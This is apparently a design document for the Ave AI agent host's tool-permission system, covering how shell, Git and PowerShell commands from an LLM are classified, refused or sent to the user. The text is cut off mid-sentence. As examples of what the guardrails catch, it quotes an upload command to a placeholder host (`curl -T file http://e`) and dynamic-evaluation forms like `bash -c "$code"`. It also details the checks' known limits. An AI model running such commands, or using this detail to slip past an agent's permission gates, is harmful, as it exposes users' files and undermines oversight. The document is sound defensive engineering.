# Permission Policy Design

This document describes the current permission-policy contract for Ave tool
execution.

## Purpose

The permission system prevents tools from executing merely because an LLM or a
plugin requested them. The host classifies the request, applies hard safety
rules, asks the user or reviewer where required, and records the result.

## Policy Files

[policy-store.ts](../../src/permissions/policy-store.ts) reads the user and
system-admin `policy.json` files. For the permission reader, a valid file is a
JSON object with numeric `version:1`. Mistyped `requireExplicitApproval` and
`managed` booleans are normalized to their safe value, `true`.
The numeric top-level `version:1` is required even when the managed file only
configures `marketplaces` or `service`. Without it, permission admission denies and user editing locks;
the section readers remain independent.
A valid admin file takes precedence for each field it states. Unstated admin
fields fall through to the user value or the default. In particular, a valid
admin file that omits `requireExplicitApproval`
preserves an explicit user `false`, even if the admin file sets `managed:true`.
An explicit admin `false` also overrides user `true`; precedence is not limited
to tightening. Without either file stating the field, explicit approval stays on.
The flag controls explicit decisions on approval cards; execution-mode,
hard-deny, and reviewer gates still apply independently.

[admin-policy-file.ts](../../src/lib/admin-policy-file.ts) classifies a failed read
as absence only when it reports `ENOENT` and `lstat` confirms no directory entry.
A dangling symlink, `ENOTDIR`, or an inconclusive entry probe remains unreadable.
Administrative policy readers use this classification. Marketplace
policy returns a blocked result on unreadable input; service resolution throws
instead of falling back to the public endpoint.

For the permission reader, unreadable files, invalid JSON, non-object JSON,
or a missing, mistyped, or unsupported version produce a
conservative permission policy: `requireExplicitApproval:true`, `managed:true`,
and user edits locked. Tool admission denies while the policy is untrusted;
a reviewer, mode or card cannot authorize past unread deny rules. Loading does not fall back to a permissive user policy,
and saving rejects before creating or opening user state. Diagnostics record
the path and failure reason without policy contents or parser exception text.
Any valid admin file also locks app-mediated user-policy edits, including one
that omits `managed` or sets it to `false`.

The same holds for the user's and a project's rules file, also while it waits in
the home content review: bytes that do not parse, or an emptied file whose hash
was recorded, hide deny rules, so admission denies with `policy-unreadable`. So
do a link, a folder or a closed folder above it where a hash was recorded; with
no hash recorded they read as absent, because Ave stores no rules through them. A
project's file stops calls in that project only. A file that cannot be read for
the moment is read again first, and each further call reads it again, so the next
good read ends the denial; the rules read before stay in memory. The reason names
the file and the review. Removing a rules file there sets it aside beside its old
place as `.<name>.damaged-<hash or time>.bak` and ends the denial without another
save. An unreadable rules file never keeps the app from starting, and a mode
change that a crash interrupted waits for a later start. Saved approvals only
grant, so an unparseable approvals file pending review reads as absent. In a home
refused at boot only parseable deny rules apply.
On Windows, the shared reader also verifies administrative ownership and DACLs
on the file and its parent using pinned, non-following handles. The
[architecture contract](architecture.md#tool-governance) describes that trust
boundary. Untrusted input follows the invalid-file path; Settings displays the
path and sanitized cause, and the app logger records the failure category.
An invalid user file cannot supply grants or bypass admission denial.
Administrative edit locking remains separate from tool admission.

### Project Rule Scope

[project-rule-files.ts](../../src/permissions/rules/project-rule-files.ts) stores project rules in the application home, keyed with the same canonical realpath and platform case folding as exact approvals. Sessions below a normal repository share the nearest eligible repository root; nested repositories keep their own rules. A `.git` directory needs a valid regular `HEAD` file and `objects` and `refs` directories. A regular `.git` file must contain a single `gitdir:` path resolving to that metadata. Linked worktrees resolve their common store through `commondir` and must have a `gitdir` backlink to this checkout's marker. Their identity remains the checkout, not the shared metadata directory. Discovery bounds reads on opened regular metadata files without launching a subprocess. An invalid or unreadable marker stops discovery and leaves the session scoped to its own cwd.

The canonical user home and every ancestor of home are excluded as inherited roots, including for sessions elsewhere below such an ancestor. A session whose cwd is exactly one of those directories keeps that exact identity. If the OS cannot provide an absolute home other than a filesystem root, discovery stays at the canonical cwd without walking up. Symlink resolution precedes discovery and home-boundary comparisons, and Windows comparisons use the same case folding as exact approvals.

Existing rule files are retained unchanged. Rules previously keyed to home or an ancestor remain available only to sessions at that exact canonical cwd; child and sibling folders no longer load them. There is no automatic copying, deletion, or expansion of those approvals. The existing project rules UI can inspect and remove them when that exact directory is selected.

## Policy Inputs

| Input | Meaning |
| --- | --- |
| Tool source | Builtin, plugin, or MCP. Used for display and audit; not a bypass. |
| Tool category | Read, write, shell, network, browser, meta, or other declared categories. |
| Trust origin | User keyboard, LLM tool argument, plugin UI, local API, routine, or headless task. |
| Project context | Normalized project root/name used for scope and audit. |
| Policy mode | Stored `strict`, `auto` or `allow`, displayed as Default, auto and Allow. A stored legacy `default` (Allow writes) reads as `strict`. |
| Execution surface | Foreground chat, background routine, inline plugin/MCP surface, or local API. |

## Decision Order

The [owner-approved permission decision tree](permission-decision-tree.md) is the sole source of decision order and the action-by-mode matrix. This document specifies evidence, execution boundaries and approval delivery; it does not define a second decision sequence.

The normalized request carries the tool/source, effective kind, lexical and canonical effect paths, trusted principal, mode, human availability and applicable rules/grants. Admission denial is terminal: an invalid manifest, corrupt policy store or protected host credential store cannot be repaired by a reviewer or approval. Forced one-shot requests never enter automatic review or approval memory. User-configured outside-read restrictions remain explicit rules.

Command-text upload and exfiltration signals, including credential-carrying URLs, are ordinary guardrails. After applicable rules and grants, an unconsented request uses a normal card in Default, the reviewer in auto, and allowance in Allow. An unconsented headless request denies before review; other headless auto requests retain reviewer-first handling. On user-owned browser and host-terminal surfaces, upload evidence always requires a normal human card, regardless of session choice; it skips logical review and denies headless. Session choices still govern actions without this evidence. A simultaneous protected mutation, critical deletion, escape or other-principal trigger still requires forced one-shot consent.

Plugin-provided MCP tools follow the same MCP row as every other MCP tool: `readOnlyHint` allows; other tools use first-use approval with per-tool memory, or the reviewer in auto. There is no server-specific mode override.

Argument rewriting finishes before authorization. User script `PreToolUse` runs before any target approval; it may block the call or replace its input, which restarts the decision, and an allow result means no objection. Exact effect identity, cancellation, manifest capabilities, SSRF and execution-time path checks remain enforced after a permission result. Permission events are emitted as best-effort structured application logs.

Shell analysis below supplies evidence. The decision tree determines when a native read proof authorizes an ordinary host invocation. Other classifier and static-analysis evidence retains its existing role.

Shell policy consumes the canonical [typed analysis and prepared execution
contract](architecture.md#process-boundaries). One parse of the original command
feeds one static pass. The pass begins with no execution proof. It returns
`static-complete` only when a registered command grammar consumes the command
name and every argument with a fixed literal role. An unknown command, unknown
option, missing operand, unsupported form or unconsumed argument is `unproven`;
literal syntax alone never supplies a default allow result. The pass does not
evaluate a derived command string, re-enter a nested dialect, replay a
statement, or model shell execution state.
A `grep` pattern remains text even when it contains path separators,
regular-expression escapes, or dollar anchors. Literal input files, pattern
files supplied with `-f`/`--file`, exclusion files, and redirection targets
remain subject to direct path checks. A substitution makes the request
unproven rather than supplying a value to later analysis.

For `git commit`, the retained operand classifier in
[shell-path-policy.ts](../../src/tools/shell-path-policy.ts) recognizes message
values as data, including attached option values. Path-like text in a literal
message does not request filesystem access. Directory options, file-backed
messages, templates and pathspec files retain path checks. Unsupported option
arity is refused rather than used to infer later operand roles. Classification
preserves the original command bytes. Redirection targets retain their direct
path checks; substitutions make the request unproven. These operand roles do
not supply execution proof: commit remains outside the checked repository-read
grammar below.

Literal dollars and percent markers remain exact filename bytes when the parser
classifies them as literal text. Active parameter, environment and command
expansions are unproven; the floor does not substitute a prepared environment
or carry a computed value into another operand. Literal path resolution follows
symlinks before parent components and refuses unresolved links. The four exact
standard-stream operands `/dev/null`, `/dev/stdin`, `/dev/stdout` and
`/dev/stderr` are recognized before host descriptor resolution. Other
descriptor paths receive ordinary checks.

Pure output data does not acquire a path role because it contains a slash or
dollar. A substitution, parameter choice, arithmetic evaluation, condition,
loop, function, callback, splat or generated argument makes the command
unproven. The pass does not preserve possible values or filesystem states across
those constructs.

The static pass does not follow command text supplied through a child shell's
`-c`, an evaluation command, heredoc or here-string. A fully literal `-c` or
evaluation-command payload has the narrow literal-evaluator evidence described below;
heredoc and here-string code payloads remain unproven. The pass does not read a
script file or infer its contents from an earlier write. File-, stdin- and
network-backed content is an accepted indirection limit only after a registered
outer-command grammar has consumed every literal operand. A program, script or
build form outside that closed grammar does not gain a fallback proof merely
because its words are literal. Loading into the current shell
through `source` or `.` remains unsupported because it changes later execution
state.

Read-only evidence comes from the existing risk contract. Unknown executables
are `unproven`, including an absolute command path; widening reads never supplies
a static execution proof. Known mutating commands retain the write boundary.
Redirect targets carry their own effect independently of the command's argument
roles.

Debugger command options (`-ex`, `-iex`, `-eiex` and their documented long
forms) carry evaluation payloads. The floor treats those payloads as opaque and
the request as unproven. Executable, symbol, core, directory and command-file
options remain direct path operands. After an argument-forwarding option or a
possible abbreviation, later arguments receive no debugger option exemptions
because they may belong to the child program.
Potential abbreviations of value-taking options consume their value
conservatively so that an option-looking filename cannot claim a later operand.
Tool risk review and the execution sandbox govern the debugger's internal
effects. A substitution remains unproven.

The `sqlite3` [argument contract](../../src/tools/shell-sqlite-arguments.ts)
defines the supported options and consumes their values before assigning positional roles.
Role assignment first requires a fixed argument count after shell expansion.
Unknown quoted scalar data may occupy one value slot; unresolved word splitting,
globbing or array multiplicity cannot shift subsequent option or positional roles.
The database operand and `-init` file remain paths; later operands and `-cmd`
values carry SQL or dot-commands. Formatting and numeric option values are data.
Database URI filenames are decoded before normal sensitive-path, symlink and
directory checks. SQL length does not affect its role or grant authority.
Literal filenames in supported SQL and dot-command operations receive the same
path checks. SQL table names are recognized in their structural context, including
single-quoted, qualified and grouped sources, joins and `IN` table forms.
Expression strings and aliases keep their data role. Explicit `.shell` and
`.system` commands are unproven because they enter another shell; their payload
is not reparsed by the floor. The Windows system-shell dialect is unsupported.
Computed filenames,
extension loading, file-backed virtual tables, command pipes, cwd changes,
unknown options and unsupported dot-command forms are refused before approval
or execution. Database URIs combined with alternate file-opening modes are also
refused because those modes can interpret filename bytes differently. Conditional
home-directory expansion is unresolved; file-loading modes keep `:memory:` as a path.
Positional script-file detection is unsupported when it can change later argument
roles; explicit `-init` and `.read` keep their program-file path checks.
Those program files and database-resident code are not read or evaluated by
this pass; they retain write-risk review and execution sandbox controls.
This contract does not establish read-only execution or change permission grants.
Shell redirects retain direct checks; substitutions are unproven.

For `find`, starting points and file-valued primaries remain paths. Name/path
patterns, regular expressions, timestamps, numeric tests, and output formats
are expression values. In particular, `-printf` takes one format, while
`-fprintf` takes an output file followed by a format. Each primary consumes
its documented operands before the next primary is read. Unsupported or
incomplete expression syntax is unproven. Primaries that launch a command from
matched paths produce runtime argv and are always unproven; no exact or broad
rule authorizes them. The shared
operand classifier consumes canonical argv, so interleaved redirections do
not consume expression operands. File redirect targets remain independently
checked; descriptor duplication/closing consumes no argv operand. A missing
redirect target is a parse failure, distinct from an explicitly empty word.
This role classification does not relax recursive mutation/execution restrictions
or shell redirection and substitution checks.

Compiler path options preserve the complete value: `-Iinclude/sub` names
`include/sub`, and `-ooutput/tool` names `output/tool`. Known options consume
one argument; unknown and sysroot-dependent forms are unproven.
The same operand classifier checks redirects separately.

HTTP and HTTPS query values remain URL data. An equals sign does not create
a local path operand. Output options, redirects and shell substitutions keep
their normal checks.

The [archive-listing parser](../../src/shared/shell-tar-listing.ts) supplies
both risk and path classification. Only recognized listing options with
explicit local archive files establish a read operation. Entry names select
archive contents; archive files retain sensitive-path and optional read-boundary
checks. Mutation, unknown options, file- or environment-supplied options,
remote transports and expandable option words are unproven.
Redirects and hidden execution still affect risk.

Supported grammar is not the same as supported authority analysis. Arithmetic
commands, C-style loops, unsupported declaration or shell-state operations,
dynamic shell programs and unproven expansion effects are explicitly declined.
The strict grammar also declines an unfinished heredoc and a variable-shaped
literal delimiter accepted by some native Bash forms; it does not return an
earlier partial command. Version-dependent arithmetic command endings with a
continuation between their closing parentheses are also declined rather than
assigned arithmetic authority. These are documented limits, not native-equivalence
claims. [shell-policy-unsupported.test.ts](../../src/tools/__tests__/shell-policy-unsupported.test.ts)
retains these refusal cohorts, while
[shell-authority-native.test.ts](../../src/tools/__tests__/shell-authority-native.test.ts)
compares supported argv, state and owned filesystem effects with the actual
native shell. PowerShell's separate function/method restriction and public
lifecycle coverage are described in the architecture contract.

## Shell Credential And Sink Classification

Host-shell credential/sink classification supplies evidence separate from raw-word rule identity. Lane B input is bounded at 2,000 characters; Lane A retains an 8,000-character executable envelope. Quoted, non-code-consuming heredoc bodies may use the separate aggregate 65,536-byte data allowance. Global executable-token and structural limits bound analysis. A refusal leaves no static proof.

The [decision tree](permission-decision-tree.md) alone routes that evidence: unproven, destructive and upload signals use ordinary mode/human handling unless they identify a separate forced floor. Host credential stores and the process ownership lock remain admission-denied. Protected control mutations, critical delete, project escape and other-principal requests require forced one-shot approval. Ordinary secret reads are not blanket admission denials. A reviewer cannot turn incomplete parsing into execution proof or relax native confinement.

Decision cost is bounded by structural limits, not elapsed time or a work-step
verdict. The floor derives immutable facts for each source node and literal token
once. Wrapper and runner command boundaries are index ranges over the original
argv. Consumers do not construct or rescan every argv suffix. The pass never
tracks variable values, taint, current-directory candidates, file provenance,
loop iterations, callbacks or mutations between commands. It never reparses a
literal payload in another dialect. A wall-clock deadline cannot change a
permission result.

The positive-proof catalogue is the only source of `static-complete`. Each
registered grammar identifies one command or wrapper form and must consume all
arguments exactly once. It may delegate a bounded index range to another
registered grammar, but cannot infer a child argv from input, files, prior state
or command output. The catalogue starts conservatively and grows by adding a
complete grammar and its refusal tests, never by adding a denylist exception.
If any stage is unproven, the whole command input is unproven; a proven sibling
does not leave behind a separately reusable allow result.

Option arity is explicit in the registered grammar. Required-value options may
consume the following word when no attached value is present. An optional-value
option never consumes the following word: a long option accepts a value only
as `--option=value`, and a registered short option accepts it only as a
same-word suffix. A bare optional-value option leaves every later word for
ordinary option or operand parsing. An unknown following option therefore
remains unproven instead of becoming an optional value.

Command resolution is a finite grammar context, separate from the input quoting
dialect. A direct shell command may use its registered builtin or cmdlet grammar.
External delegation through `env` or Bash `exec` permanently
switches the child range to native-executable grammar: a native program does not
inherit the parent's builtin, cmdlet or alias grammar. Bash `command` preserves
its shell context, and `builtin` accepts only the registered Bash builtin subset.
Unknown delegated names remain unproven even if they spell a known cmdlet.

The grammar's `changesState` flag is a conservative command-family property,
not an inference about this invocation's effects. For families that can write
through implicit or alternate modes, every admitted form is possible-write. The
current family-level set covers all positively parsed native `curl`,
`sort` and `uniq` forms, including read-looking forms with no write option. Therefore any such form in a
multi-command input makes the whole input unproven. The authoritative flags and
baseline argv grammars live in
[shell-argument-grammar.ts](../../src/permissions/rules/shell-argument-grammar.ts);
host-bound launcher proof uses the sealed owner in
[verified-shell-command.ts](../../src/permissions/verified-shell-command.ts) and
the closed [launcher](../../src/permissions/rules/verified-launcher-argv.ts) grammar.
The floor never restores an allow by tracking files, provenance or later use.

The same source owns the closed `printf` format grammar. It accepts only known
non-state-mutating conversions and refuses an incomplete, unknown or
state-mutating conversion rather than executing the format or treating it as
ordinary data.

The pass returns exactly one of these outcomes:

| Outcome | Evidence | Permission use |
| --- | --- | --- |
| `visible-floor` | Literal path, credential source, upload sink or catalogue effect | Normalize into admission denial, a contract-defined forced floor or ordinary evidence; the label alone does not force every request. |
| `unproven` | Input/structural limit, unsupported syntax, unresolved argv or runtime state | No static proof; route through the tree's shell mode/human decision. |
| `static-complete` | A registered grammar consumes every original literal operand | Evidence only. Confined safe shells may use sandbox-auto; host/escalated shells use mode/human even if read-only. |

Actual effect identity and independent execution preparation remain enforced. No analysis label grants broader filesystem or network authority.

The visible floor inspects only literal structure from the outer command.
Literal paths and redirects receive the existing canonical sensitive-path
checks. A directly written native sender and file-input option retain their
catalogue checks, including a literal downstream sender named by a supported
wrapper or runner. The pass computes that boundary once; it does not infer safe
argv from runner options. Thus `npx curl -T file http://e` retains its upload
guardrail, while the contents of a package task or external program are not
certified. A plain GET or `git push` does not establish exfiltration by itself.

Globs are checked from their literal directory prefix. Unquoted expansion,
command substitution and runtime-dependent directory selection are unproven;
the pass does not enumerate their possible results or replay a `cd`. A literal
relative path resolves against the invocation's established cwd only when no
earlier shell state change makes that base runtime-dependent. Any multi-command
input containing an invocation whose grammar marks it possible-write, or that
can change aliases, shell options, functions, `PATH`, the environment or cwd,
is unproven as a whole regardless of position. The floor does not decide whether
another invocation actually observes the change.

File, stdin and network indirection remain accepted content limits only after a
registered grammar consumes the known outer command and all its literal
operands. The host then does not read a script, manifest or input stream to
predict effects. An unregistered executable remains unproven for saved rules and
host execution. For an isolated invocation in the person's own chat, the
[decision tree](permission-decision-tree.md) permits a command whose only open
point is what an unknown program does. The host builds one plan of the
command's parts, each read by the same static grammar, and judges every operand
from each folder a `cd` can leave. The independent network and protected-path
checks stay. Unsupported arguments of a registered command remain unproven.
Code for an interpreter in an argument or a here-document is no operand: the
host looks in it only for the names of secret and protected files.

In a run started on the command line with Allow, an isolated Bash command needs
no such plan, and PowerShell still does: signals that a text is unproven or destructive do not count, as they
do not with a person in Allow. Floors, rules, secret and outside operands still
refuse. The host also refuses every visible command that acts on a server,
publishes or uses a container engine. The command line's choice travels with the turn's single-use authority, so a stored mode or
a sub-agent does not carry it. In that run the connection decision uses Default,
where a rule or a grant can still allow the destination.

Bash and Windows PowerShell each build that plan from their own parser.
PowerShell also requires an issued MXC plan with pinned startup, and the path
scan checks for separate uncertainty. An executable path written with `./`,
`.\` or a drive qualifies when it is in the project, so `.\check.ps1` runs like
any project script; one that is outside or protected asks. The `&` and `.`
operators, redirections and unresolved arguments keep their existing
decisions.

Runtime argv producers,
including `xargs`, command-launching `find` forms, parallel runners and a
PowerShell pipeline into `&` or `Start-Process`, are always unproven.
A matching rule is not static execution proof. There is no same-input
file-provenance or execution-state model.

Literal-payload dynamic evaluation has one narrow exception. A registered,
closed evaluator grammar must recognize a single outer simple command, consume
every option and operand, and identify a fully literal payload. This covers the
supported direct builtin `eval "ls"` and `Invoke-Expression 'dir'` forms on an
independently proven outer host; the names alone are not enough. The verified
nested-launcher recipe below uses this same literal-evaluator evidence. An
unknown option, including an unsupported common parameter, makes the request
unproven; mode/rule routing remains owned by the decision tree. For example, a common parameter on
`Invoke-Expression` is unsupported unless the evaluator grammar lists it.
Every payload and other operand must be literal, with no variable, substitution,
splat, concatenation, block, callback or generated string.

When the evaluator grammar succeeds, the payload remains opaque: analysis does not parse it, inspect paths inside it or infer its effects. It supplies literal-evaluation evidence without granting execution. The permission pipeline applies applicable rules, forced floors and mode/human behavior to the complete original request.

The exact key preserves the complete outer command's raw words: quote style,
raw content, program spelling, case, module qualifier and paths. Only whitespace
between words is canonicalized. The exact rule is the user's approval of that
literal text, not a proof about the payload. A visible path, credential or
upload sink remains independently classified under the decision tree.

Every other dynamic form remains `unproven`; a rule cannot mint static proof.
This includes `Invoke-Expression $code`, `& $command`, `bash -c "$code"`,
PowerShell splats, script-block invocation, `InvokeScript`,
`AddScript().Invoke()`, `[ScriptBlock]::Create`, shell functions, loops,
callbacks, command names built from output, and commands whose meaning depends
on a file or cwd changed earlier in the same input. The floor does not simulate
any of these constructs to recover an allow result.

`make` has no positive command grammar. Its variable assignments, evaluation
options and build files can select executable code, so even a literal invocation
is unproven. It receives no literal-evaluation proof.

Verified launcher admission is available only to the canonical host Bash
and PowerShell tools. The host issues a sealed in-process handle bound to the
original raw command, dialect and resolved cwd. The same handle carries the
original parse and a plan containing the proved absolute executable, owned argv
and effective child-environment controls. Permission checks, approval suggestions
and execution must use that matching identity. Execution renders only the owned
absolute image and argv; it never resolves the admitted program through PATH.
The original command remains the exact-rule and cache identity. Serialized input,
other classifier consumers and manually typed terminal commands cannot mint the
handle and receive no native proof from a matching rule.

This admission accepts one fully literal simple outer command only. Assignments,
unregistered wrappers, compound commands, pipelines, redirects and preceding
state changes refuse. The closed Bash launcher recipe below is a separate
literal-evaluation form, not general wrapper delegation. An absolute path alone
or startup-suppression flags alone supply no authority.

### PowerShell static scope boundaries

The PowerShell floor simulates a nested body only when it runs inline in the
same scope. A literal `-InFile` operand of `Invoke-WebRequest` or
`Invoke-RestMethod`, bound by any parameter prefix, returns the `visible-floor`
upload sink when every body that encloses it is a control-statement body:

- `if`, `elseif` and `else`;
- `switch` and its clause bodies;
- `foreach`, `for`, `while` and `do`;
- `try`, `catch` and `finally`.

Script-block bodies open a separate scope or depend on runtime, so the floor
declines them and returns `unproven`, which still forces the modal ask:

- `& {}` and `. {}`;
- `ForEach-Object` (including `foreach` and `%` as a pipeline stage) and
  `Where-Object` blocks;
- any scriptblock passed as an argument or assigned as a value.

A control body inside a script block is declined, because the script block
decides. The floor never replays state from another scope: a variable operand,
or a value assigned outside the body, is declined in every body. A sensitive
literal still visible in the outer command keeps its own floor.

### Unattended Git Work With a Remote

In Allow mode everyday Git work, a push included, runs without a question also
when nobody is there, in a run that a schedule started as well. After a page and
a file, only a run with Allow on the command line goes on with it.

An address that a repository has had since before this conversation counts as its
own, where its settings are closed to isolated commands. That holds for the
project's own repository and its linked working trees on every system, and for a
repository nested in the project on macOS only. Any other address needs a saved
rule for its host.

On Windows, `git fetch`, `git pull` and a push from a project with a pre-push
hook do not work yet when nobody is there. Ave refuses them before the remote is
asked and says so. Other pushes work.

### Unattended Push With a Pre-push Hook

When nobody is there, Ave runs the repository's `pre-push` hook isolated, with
`git hook run --to-stdin`, before it pushes. That needs Git 2.40 or newer in the
isolated shell; Ave asks the version first and refuses the push with an older
one. A push without such a hook does not need it.

### Checked Repository Reads

A direct native Git command can receive `static-complete` only through the
canonical host-tool handle above, a protected fixed-installation executable
proof and a supported version probe. The supported version range is Git 2.x
from 2.54 onward; an unknown version, a different major version or a PATH-derived
installation is unproven. Fixed Git installations are registered only on macOS
and Linux; Windows Git admission remains unproven. Two recipe facts must be re-proven
before a Windows installation is registered. Git for Windows maps only an exact
`/dev/null` file open to `nul`; `core.hooksPath=/dev/null` is a directory prefix,
so hooks resolve to `<drive>:\dev\null\<hook>`, which a non-administrator can
create. Windows needs a hooks value that a non-administrator cannot create. The
version probe also accepts only the upstream `git version X.Y.Z` spelling, while
Git for Windows reports `X.Y.Z.windows.N`; the probe must accept that format
without accepting other suffixes. The original raw words,
quoting and program spelling remain the rule identity. The shared executable
verifier, Bash literal-evaluation recipe and unproven runtime recipes retain
their existing contracts.

The positive grammar consumes every argument of one literal simple outer
command. Its scope is no-patch `log`/`show` with closed built-in formats,
name/raw `diff` between two revisions, closed `rev-parse` queries and
verification, and closed `branch --list` forms. The two-revision comparison
executes as `diff-tree -r --no-commit-id` with the owned metadata-only output
options. It never uses the porcelain filesystem-comparison fallback when the
repository disappears; a missing repository fails. This rewrite leaves the
original raw command as the exact-rule identity. It does not admit arbitrary
revision syntax, format strings, options or path operands. The ordinary host
verifier also checks local `remote -v` and `tag --list`, and admits closed
`status` forms when it can bind the real full index, prove local worktree
inputs and rule out clean filters, nested repositories and gitlinks. Status
disables optional locks and refuses split, sparse and unsupported indexes.
Cached/staged diffs, worktree diffs, patch output, mutation, remote operations
that contact a server, wrappers, environment assignments, compounds, pipes
and redirects remain unproven. Cached/staged diff reads can refresh a shared split-index file's
mtime even with optional locks disabled. A check-time index inspection cannot
exclude a later split-index swap, so index comparisons remain unproven.
Unsupported input offers no checked repository-read proof. Permission routing
still follows the decision tree, including auto review before headless fallback.

Before issuing a plan, the host inspects the authorized real cwd without
launching Git against repository configuration. That exact directory must contain
a real `.git` directory; ancestor discovery, gitfiles, linked worktrees, bare
repositories and external metadata are not admitted. A bounded non-following
walk covers the entire metadata tree and rejects symlinks, multiply linked
regular files, reparse points and special entries. Any `commondir` metadata
entry at any depth, root `.git/worktrees` administration even when empty,
`objects/info/alternates` and `objects/info/http-alternates` refuse. A main
checkout with linked-worktree administration therefore also refuses. These
metadata-path refusals match case-insensitively. The walk is limited to 4,096
entries and 32 levels; unreadable or over-limit evidence refuses.
The [repository-input inspector](../../src/permissions/rules/git-repository-inputs.ts)
owns these limits and the accepted configuration syntax. Configuration reads
are limited to 64 KiB per regular file; escapes, continuations, quoted values,
non-ASCII spelling, ambiguous or unsupported syntax refuse. Parsing rejects every
`include` and `includeIf` section, mailmap settings, `diff.orderFile`,
`core.worktree` and every `extensions` setting. The initial reference backend is
`files` only.

The host binds absolute `--git-dir`, `--work-tree`, `GIT_DIR`, `GIT_WORK_TREE`
and `GIT_CEILING_DIRECTORIES` values to that checked cwd and metadata. It removes
all case-insensitive inherited `GIT_*` selectors and loader/runtime selectors
before installing its owned environment. System and global configuration are
disabled, and `GIT_REFERENCE_BACKEND=files` overrides later reference-storage
configuration. The child also receives an owned `GIT_INDEX_FILE` pointing to
`.ave-readonly-index` beside the verified executable. That path must be absent:
a non-following check accepts only `ENOENT`, and its installation parent is
already verified as host-owned and non-writable by the user. Nothing is
created there. Existing entries, links, permission errors or unknown evidence
refuse. This prevents even implicit index reads in tree plumbing from opening
a mutable repository split index and refreshing its timestamps. Trusted
administrator changes remain outside the verified-install boundary.
The forced argv/environment recipe disables optional locks,
lazy fetching, replacement objects, pager, prompts, credentials, transport,
tracing, hooks, filesystem monitors, external diff/text conversion and signature
verification. It forces built-in formats and refname sorting, disables mailmap
use explicitly and overrides diff ordering with the Git null path `/dev/null`.
The [owned argv/environment recipe](../../src/permissions/rules/git-readonly-argv.ts)
owns the exact accepted options and forced values. Caller options cannot undo
these controls. Command-line overrides and owned environment selectors retain
precedence over repository configuration; the grammar excludes operations that
would invoke a configured filter or transport.

The host waits for the actual child close, including after cancellation or
an error, before rerunning the same repository-input inspector and comparing
its evidence with the checked state. The bounded state records the full `.git`
inventory, entry types, file identities and change timestamps. It also records
the worktree root and every physical ancestor through the filesystem root,
including their identities and change timestamps, within the 32-level bound.
The fingerprint includes the stat-reported device, inode, mode, uid, gid, size,
link count, mtime and ctime, plus configuration content hashes. POSIX mode
changes are covered where the filesystem reports them. Windows evidence covers
these reported stat fields, inventory and configuration bytes, with non-following
reparse checks at inspection; it does not attest POSIX permissions or DACLs.
A permission change invisible to those stat fields cannot change this digest.
Read-access timestamps are excluded. The inspector rechecks the recorded
evidence before returning. This provenance detects a detached, replaced or
restored root or ancestor. Unrelated concurrent directory activity at one of
these roots can conservatively discard an otherwise benign read. Missing or
unreadable metadata, a new link or routing file, a changed ref or packed-ref
type, a replacement root or ancestor, or any evidence mismatch discards both
stdout and stderr.
The agent receives only `Read-only Git output discarded: repository metadata changed during execution.`
with an error result. Output stays private until this check succeeds: checked
reads publish no live output, output artifact or background handle. Their
private display buffer retains the ordinary output bound.

Owner decision 2026-10-27 accepts only this confidentiality residual: a
deliberate concurrent same-user mutation after checking may make an admitted
read print content from any same-user-readable outside file when that content
parses as a reference, such as an object-id line or symbolic reference. The
file need not belong to another repository. The revision-only plumbing and
post-run discard are required mitigations; these inspections do not atomically
bind every child open or provide a race-free confidentiality guarantee. The
acceptance covers no broader file-content disclosure, helper execution, file
writes or transport. An unsafe repository already present at check time still
refuses.

The [native external key](headless-secret-encryption.md) contains exactly 32
raw bytes, with no hexadecimal or Base64 decoding. A 40- or 64-character
object-id line, with or without a trailing newline, is not an accepted key
file. Its configured and canonical paths retain the existing sensitive-path
and sandbox deny floors; this format check makes no claim about other secrets.

Visible path, credential and sink evidence still enters the decision tree. A checked plan does not turn a refused command into a checked one and supplies no extra grant. Host execution uses the mode/human route; confined execution uses its actual plan. Opaque literal-evaluator payloads are not inspected to discover repository operations or mint checked proof. Separately governed host services retain their own controls.

### Implicit Configuration And Launcher Startup

Implicit configuration is part of the argument-grammar proof. A program that
can load user or system settings which execute a helper, add arguments, upload
data or select output paths is unproven unless the admitted argv disables that
loading. The grammar records the disabling first argument and checks it at the
actual delegated program boundary, including after `env` or a runner.

Native `wget` has no positive grammar because configuration suppression is not
reliable across supported versions. Native `curl` requires exactly `-q` or
`--disable` as its first argument. A later or grouped `-q` is insufficient;
`-K` and `--config` are outside its positive grammar even after suppression.
Unknown options still refuse, and visible upload, destructive and sensitive-path
evidence remains independent. A matching exact or broad allow cannot turn
these refusals into a positive grammar proof. A case-insensitive command-shell alias that
also names a known native program must satisfy both grammars, since editions
can resolve it differently. A missing native grammar refuses the alias too.
Thus direct `curl` and `wget` aliases remain unproven; use a supported explicit
native delegation or the full cmdlet name for an unambiguous grammar.
Detection still uses the alias union to retain visible floors. Native
delegation never uses a cmdlet's grammar. Widening any removed
configuration-dependent form requires a separate complete grammar review.

Managed PowerShell execution and parsing require a separate startup proof.
`-NoProfile` suppresses profiles only. `-SettingsFile` replaces the system-wide
JSON file only, and an inherited `PSModulePath` can be augmented at startup.
Neither is a proof that user configuration cannot select execution.

The shared [verified-executable.ts](../../src/shared/verified-executable.ts)
primitive proves host-owned fixed candidates and their declared installation
roots; a declared directory requires a complete tree walk. Roots must cover the
image. It never accepts command-supplied candidates or resolves through PATH.
This proves the declared files/trees and ancestors, not binary signatures or an
arbitrary binary's transitive library closure. Fixed OS-provided images retain
the protected OS loader/library trust boundary; self-contained installations
must declare their installation root. It supplies no general admission for
arbitrary binaries or compiled-in user-controlled dependency paths.
Omitted roots default to the executable directory, preserving the outer
PowerShell installation contract. Proof and refusal are cached by platform and
the complete candidate/root specification; one root cannot lend another proof.

Parser and execution resolve the same protected absolute installation. PATH,
portable copies, per-user package roots and agent-writable installation entries
never qualify. Admission verifies the installation and its ancestors before any
native parser can run. Missing or unverifiable installations are unproven and
cannot start a parser, even when a rule was stored. A new or repaired
installation requires an application restart; stale refusal cannot grant
authority. Successful proof trusts only changes
excluded by the host-trust boundary.
POSIX admission requires root ownership, no group/other write or current write
access on every ancestor and installation entry. On macOS the fixed system
helper must return one complete plain permission record per requested entry;
attributes may mark the permission row, while extended ACL records, empty, truncated or unfamiliar output refuse.
Windows admission requires non-reparse native ACL snapshots with only trusted
system-principal ownership and mutation rights. Symlinks, elevated agents,
special entries or incomplete evidence refuse. The fixed installation walk has
65,536-entry and 64-level bounds; trusted administrator updates are host trust.

On macOS and Linux each native parser and execution child receives a fresh
host-owned `XDG_CONFIG_HOME` and settings file before startup. Host execution
preserves the caller's HOME. The first command disables module autoload,
replaces the runtime module path with exactly `$PSHOME/Modules`, and imports
Utility and Management by their absolute installation manifest paths using
the engine's core import command. An initialization error terminates before
